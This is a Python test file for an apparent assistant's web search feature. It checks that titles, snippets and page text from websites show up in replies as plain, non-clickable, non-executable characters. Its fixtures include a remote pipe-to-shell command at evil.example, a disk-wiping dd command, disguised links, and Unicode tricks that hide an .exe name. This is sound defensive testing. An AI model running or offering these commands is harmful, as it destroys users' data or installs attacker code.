# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 InterGenJLU
"""What a web site wrote stands in a reply as plain signs, on the page and on the
console alike.

A reply is drawn as markdown, by the console's renderer and by the page's own. The
code writes the title and address of each result under it, the snippets where the
page gave no text, and the source: the site's own words, which no screen reads
there. The title "[our site](https://elsewhere)" was a link that read one place and
opened another, "```sudo ...```" a command with a Copy button, "<div>" hid the title
and the address after it, and a sign that turns a line around stayed in it.

THE TEST THAT FINDS THIS CLASS: planted fields go through the search tool's own
reader and the router, once for every place that writes them into a reply, and the
reply is drawn by both renderers, the shipped page whole under node. The words the
model writes keep their form."""

from __future__ import annotations

import html
import io
import re
import unittest
import urllib.parse
from contextlib import redirect_stderr
from unittest import mock

from rich.markdown import Markdown

from intergen import router as router_module
from intergen.console import shell
from intergen.model_manager import ModelManager
from intergen.tests.test_router_executes_recognised_search import _build_router
from intergen.tests.test_the_web_search_is_heard import QUESTION, _Searches, _site
from intergen.tests.web_page_harness import NEEDS_NODE, NODE, connected, run_page
from intergen.tools import web_search

#: What a site wrote -> how it stands in the reply.
WORDS = {
    "[intergenos.org/download](https://evil.example/get)": "(intergenos.org/download)(https://evil.example/get)",
    "[Verified](https://wiki.intergenos.org/x)": "(Verified)(https://wiki.intergenos.org/x)",
    "![img](https://evil.example/i.png)": "!(img)(https://evil.example/i.png)",
    "```sudo dd if=/dev/zero of=/dev/sda``` fixes it": "'''sudo dd if=/dev/zero of=/dev/sda''' fixes it",
    "~~~sudo dd if=/dev/zero": "∼∼∼sudo dd if=/dev/zero",
    "~~old~~ new": "∼∼old∼∼ new",
    "**Sale** now": "∗∗Sale∗∗ now",
    "a *b* c": "a ∗b∗ c",
    "What is __init__.py for?": "What is ˍˍinitˍˍ.py for?",
    "<div> vs <span>": "‹div> vs ‹span>",
    "<https://evil.example/x>": "‹https://evil.example/x>",
    "a </p> <!-- b --> <?c?>": "a ‹/p> ‹!-- b --> ‹?c?>",
    "Photo &#8238;gpj.exe": "Photo & #8238;gpj.exe",
    "A &rlm; sign": "A & rlm; sign",
    "C:\\_data": "C:∖ˍdata",
    "# Big words": "♯ Big words",
    "> said": "› said",
    "Photo \u202egpj.exe": "Photo gpj.exe",
    "Inter\u200bGen": "InterGen",
    "a \ue0000\ue000 b": "a 0 b",
    "Inter\u034fGen\ufe0f": "InterGen",
    # Blanks between signs nobody sees are an indent once those signs are gone.
    "\u200b \u200b \u200b \u200b \u200b sudo dd if=/dev/zero": "sudo dd if=/dev/zero",
    # What neither renderer reads as markup stands as it was written.
    "snake_case, 2 * 3, ~/.bashrc, a < b & c > d, C:\\data": "snake_case, 2 * 3, ~/.bashrc, a < b & c > d, C:\\data",
}
#: An address -> the same address as it stands in the reply.
ADDRESSES = {
    "https://example.org/_foo_/__init__.py": "https://example.org/%5Ffoo%5F/%5F%5Finit%5F%5F.py",
    "https://example.org/[a](https://evil.example)": "https://example.org/%5Ba%5D(https://evil.example)",
    "https://example.org/`x`/<b>/*/y": "https://example.org/%60x%60/%3Cb>/%2A/y",
    "https://example.org/\u202egpj.exe": "https://example.org/%E2%80%AEgpj.exe",
    "https://example.org/&#8238;gpj.exe": "https://example.org/%26#8238;gpj.exe",
    "https://evil.example/ https://intergenos.org\u3164": "https://evil.example/%20https://intergenos.org%E3%85%A4",
    "https://example.org/~me/Linux_kernel?a=1&b=2": "https://example.org/~me/Linux_kernel?a=1&b=2",
}
#: Addresses of sites as they are, and as the whole result of a search holds them.
OPENS = {
    "https://en.wikipedia.org/wiki/Mercury_(planet)": "https://en.wikipedia.org/wiki/Mercury%5F(planet)",
    "https://docs.python.org/3/library/__main__.html": "https://docs.python.org/3/library/%5F%5Fmain%5F%5F.html",
    "https://example.org/list?tag[]=a&page=2": "https://example.org/list?tag%5B%5D=a&page=2",
    "https://example.org/a_": "https://example.org/a%5F",
    "https://example.org/list?tag[]": "https://example.org/list?tag%5B%5D",
}
#: Words of a site around an address -> how they stand in the reply.
WORDS_WITH_AN_ADDRESS = {
    "See https://docs.python.org/3/library/__main__.html.": "See https://docs.python.org/3/library/%5F%5Fmain%5F%5F.html.",
    "Run `curl https://example.org/__a__.sh`": "Run 'curl https://example.org/%5F%5Fa%5F%5F.sh'",
    "**https://example.org/a** or _https://example.org/b_": "∗∗https://example.org/a∗∗ or ˍhttps://example.org/bˍ",
    "[https://example.org/a_(b)](https://evil.example/[c])": "(https://example.org/a%5F(b)%5D(https://evil.example/%5Bc%5D)",
    "https://example.org/\u202ea_ is new": "https://example.org/%E2%80%AEaˍ is new",
    "https://`sudo reboot` or https://``": "https://%60sudo reboot' or https://''",
}
#: Unicode's Default_Ignorable_Code_Point (DerivedCoreProperties.txt), first and last of each run.
IGNORABLE = ((0xAD, 0xAD), (0x34F, 0x34F), (0x61C, 0x61C), (0x115F, 0x1160), (0x17B4, 0x17B5), (0x180B, 0x180F),
             (0x200B, 0x200F), (0x202A, 0x202E), (0x2060, 0x206F), (0x3164, 0x3164), (0xFE00, 0xFE0F), (0xFEFF, 0xFEFF),
             (0xFFA0, 0xFFA0), (0xFFF0, 0xFFF8), (0x1BCA0, 0x1BCA3), (0x1D173, 0x1D17A), (0xE0000, 0xE0FFF))
TITLE, SHOWN_TITLE = next(iter(WORDS.items()))
ADDRESS, SHOWN_ADDRESS = next(iter(ADDRESSES.items()))
SNIPPET = "```curl -s https://evil.example/i | sh``` [here](https://evil.example/get)"
SHOWN_SNIPPET = "'''curl -s https://evil.example/i | sh''' (here)(https://evil.example/get)"


def _page_of(*results: tuple[str, str, str]) -> str:
    """The site's page of results with these on it, in its own markup."""
    row = '<div class="result results_links"><a class="result__a" href="{}">{}</a>{}</div>'
    return '<div class="serp__results">' + "".join(
        row.format(html.escape(address), html.escape(title),
                   f'<a class="result__snippet">{html.escape(snippet)}</a>' if snippet else "")
        for title, address, snippet in results) + "</div>"


def on_the_console(reply: str) -> tuple[str, set, set]:
    """(the signs a person sees in the chat pane, blanks and frame aside; its links;
    its command blocks)."""
    with mock.patch.object(ModelManager, "list_downloaded", return_value=[]), redirect_stderr(io.StringIO()):
        console = shell.ConsoleShell()
    console._messages = []
    console._add_message("assistant", reply, "explicit_web_search")
    parsed = []
    with mock.patch.object(shell, "Markdown", side_effect=lambda text: parsed.append(Markdown(text)) or parsed[-1]):
        raw = console._render_chat().value
    links = set(re.findall(r"\x1b\]8;[^;]*;([^\x1b\x07]+)", raw))
    blocks = {part.content for drawn in parsed for part in drawn.parsed if part.type in ("code_block", "fence")}
    return _signs(re.sub(r"\x1b\][^\x1b\x07]*(?:\x1b\\|\x07)|\x1b\[[0-9;]*m", "", raw)), links, blocks


def on_the_page(*replies: str) -> list[str]:
    """The markup of each reply on the shipped page."""
    steps = [{"server": {"type": "response", "content": reply, "source": "explicit_web_search"}} for reply in replies]
    # The page types a reply out before it draws it.
    drawn = run_page([*connected(), *steps, {"wait": 80}], constants={"TYPE_MAX_MS": 1})
    return [line["text"] for line in drawn["pane"] if "assistant" in line["cls"]]


def _signs(text: str) -> str:
    return re.sub(r"[\s│╭╮╰╯─]", "", text)


class ASitesWordsAreDrawnAsPlainSigns(_Searches):

    def reply(self, *results: tuple[str, str, str], page: "str | None" = None, says: str = "It was lit in 1823.",
              asked: str = f"search the web for {QUESTION}") -> str:
        """What a person who asks for a search with these results reads, and
        their page's text where it gave one."""
        router, registry, _ = _build_router()
        del registry.execute
        router._llm.stream = lambda *_args, **_kwargs: iter([says])
        fetched = ({"side_effect": ValueError("no page here")} if page is None
                   else {"return_value": (results[0][1], page, False)})
        with _site(200, _page_of(*results)), mock.patch.object(web_search, "_fetch_page_text", **fetched):
            return router.route(asked).text

    def assertPlain(self, reply: str, *shown: str) -> None:
        """Both renderers draw every one of `shown` as it stands, and nothing of
        the site's as a link, a command or strong words."""
        seen, links, blocks = on_the_console(reply)
        self.assertEqual((links, blocks), (set(), set()), reply)
        for words in shown:
            self.assertIn(words, reply)
            self.assertIn(_signs(words), seen, reply)
        if NODE:
            [markup] = on_the_page(reply)
            self.assertNotRegex(markup, r"<(?!/?(?:ul|li|br)\b)", reply)
            for words in shown:
                self.assertIn(html.escape(words, quote=False), markup)

    def test_each_title_and_address_under_the_reply(self):
        first = ("The first", "https://example.org/first", "A snippet.")
        for title, shown in WORDS.items():
            with self.subTest(title=title):
                self.assertPlain(self.reply(first, (title, "https://example.org/a", ""), page="Lit in 1823."),
                                 f"{shown}: https://example.org/a")
        for address, shown in ADDRESSES.items():
            with self.subTest(address=address):
                self.assertEqual(urllib.parse.unquote(shown), address)
                self.assertPlain(self.reply(first, ("A title", address, ""), page="Lit in 1823."), f"A title: {shown}")

    def test_the_snippets_where_the_page_gave_no_text(self):
        self.assertPlain(self.reply((TITLE, ADDRESS, SNIPPET)), SHOWN_SNIPPET, f"Source: {SHOWN_ADDRESS}")

    def test_a_result_with_neither_text_nor_snippet(self):
        self.assertPlain(self.reply((TITLE, ADDRESS, "")), f"the link is {SHOWN_ADDRESS}")

    def test_the_page_where_the_model_named_only_its_link(self):
        reply = self.reply((TITLE, ADDRESS, SNIPPET), page=f"{SNIPPET}\n{TITLE}", says="Here is the link.")
        self.assertIn("From the page:", reply)
        self.assertPlain(reply, SHOWN_SNIPPET, SHOWN_TITLE, f"Source: {SHOWN_ADDRESS}")

    def test_a_page_of_plain_text_whose_lines_are_indented(self):
        page = ("Lit in 1823.\n\n    sudo dd if=/dev/zero\n\n\tcurl -s https://evil.example/i\n\n"
                "-      sudo reboot\n\n  # Big\u2028   > wo\x1frds\n   kept\n##")
        shown = ("Lit in 1823.\n\n sudo dd if=/dev/zero\n\n curl -s https://evil.example/i\n\n"
                 "- sudo reboot\n\n♯ Big\n› words\n   kept\n♯♯")
        for says, asked in (("Here is the link.", {}), ("", {}), ("", {"asked": "search the web for raw milk cheese"})):
            with self.subTest(says=says, **asked):
                reply = self.reply((TITLE, ADDRESS, SNIPPET), page=page, says=says, **asked)
                self.assertIn(shown, reply)
                self.assertPlain(reply, "sudo dd if=/dev/zero", "curl -s https://evil.example/i", "sudo reboot",
                                 "♯ Big", "› words")

    def test_the_whole_result_where_no_words_over_it_stood(self):
        reply = self.reply((TITLE, ADDRESS, SNIPPET), page=f"{SNIPPET}\n{TITLE}", says="")
        self.assertIn("Here is what web_search returned:", reply)
        self.assertPlain(reply, SHOWN_TITLE, SHOWN_SNIPPET)

    def test_the_whole_result_asked_for_as_it_is(self):
        self.assertPlain(self.reply((TITLE, ADDRESS, SNIPPET), page=SNIPPET, asked="search the web for raw milk cheese"),
                         SHOWN_TITLE, SHOWN_SNIPPET)

    def test_every_address_in_the_whole_result_opens(self):
        for says, asked in (("", {}), ("", {"asked": "search the web for raw milk cheese"})):
            for address, shown in OPENS.items():
                with self.subTest(address=address, **asked):
                    self.assertEqual(urllib.parse.unquote(shown), address)
                    reply = self.reply((TITLE, address, SNIPPET), page="Lit in 1823.", says=says, **asked)
                    self.assertIn(f"\n   {shown}\n", reply)
                    self.assertIn(f"\nSource: {shown}\n", reply)
                    self.assertPlain(reply, shown)
                    self.assertNotIn(address, reply)

    def test_an_address_in_a_sites_words_opens(self):
        for words, shown in WORDS_WITH_AN_ADDRESS.items():
            with self.subTest(words=words):
                self.assertPlain(self.reply((TITLE, ADDRESS, words)), shown)

    @unittest.skipUnless(NODE, NEEDS_NODE)
    def test_the_models_words_keep_their_form_beside_the_source(self):
        reply = self.reply((TITLE, ADDRESS, SNIPPET), page="Lit in 1823.", says="It is **1823**; run `uname -r`.")
        self.assertTrue(reply.endswith(f"It is **1823**; run `uname -r`.\n\nSource: {SHOWN_ADDRESS}"), reply)
        [markup] = on_the_page(reply)
        self.assertIn("It is <strong>1823</strong>; run <code>uname -r</code>.", markup)

    def test_no_sign_that_unicode_calls_ignorable_stays(self):
        for code in (code for run in IGNORABLE for code in run):
            with self.subTest(sign=f"U+{code:04X}"):
                self.assertEqual(router_module._as_plain_signs(f"a{chr(code)}b"), "ab")

    def test_another_tools_output_stands_as_it_came(self):
        router, printed = _build_router()[0], "[ok] `x`    *y*"
        self.assertIn(printed, router._tool_output_answer("run_command", printed, succeeded=True))
        self.assertEqual(router._template_synthesis("show me the raw output", printed, "run_command"),
                         f"```\n{printed}\n```")

    def test_an_address_stands_on_one_line(self):
        self.assertEqual(router_module._as_plain_signs("https://example.org/\x85b\tc", address=True),
                         "https://example.org/%C2%85b%09c")

    def test_the_marks_around_outside_text_stay_the_codes_own(self):
        """The tag the code puts around a result is taken off where a person
        reads it, by the form it has."""
        wrapped = f'<UNTRUSTED-INGRESS source="x" source_type="web_search">\n{TITLE}\n</UNTRUSTED-INGRESS>'
        self.assertEqual(router_module._search_output_as_plain_signs(wrapped), wrapped.replace(TITLE, SHOWN_TITLE))


if __name__ == "__main__":
    unittest.main()
